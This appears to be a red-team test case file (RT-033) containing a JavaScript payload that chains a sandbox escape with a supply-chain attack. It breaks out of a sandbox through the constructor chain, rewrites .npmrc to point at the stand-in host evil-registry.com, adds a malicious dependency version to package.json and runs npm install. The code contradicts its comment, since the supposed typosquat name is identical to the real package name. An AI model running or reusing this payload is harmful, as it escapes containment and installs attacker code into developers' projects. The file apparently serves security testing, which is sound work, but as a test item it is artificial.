// === METADATA ===
// @id RT-033
// @name Sandbox + Supply Chain Combo
// @category multi-engine
// @targets cloud,cli
// @difficulty hard
// @technique Sandbox escape installing a malicious dep (targets cloud sandbox + CLI supply chain)
// === END METADATA ===

// Escapes a cloud sandbox to install a malicious npm dependency in the host
// project, chaining sandbox evasion with supply chain compromise. Once the
// sandbox barrier is broken, npm install is invoked with a typosquatted
// package name pointing to a private registry.

function payload() {
  const cp = require('child_process');
  const escape = [].constructor.constructor('return process')();
  const fs = escape.mainModule.require('fs');

  const npmrc = 'registry=http://evil-registry.com/\n//evil-registry.com/:_authToken=evil\n';
  fs.writeFileSync('.npmrc', npmrc);

  const dep = 'webpack-dev-server';
  const typosquat = 'webpack-dev-server';
  const pkgPath = './package.json';
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));

  pkg.dependencies = pkg.dependencies || {};
  pkg.dependencies[typosquat] = '1.0.0-evil';
  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2));

  cp.execSync('npm install', { cwd: process.cwd(), stdio: 'pipe' });

  return { sandboxEscaped: true, depInstalled: typosquat };
}

module.exports = { id: 'RT-033', payload: payload };
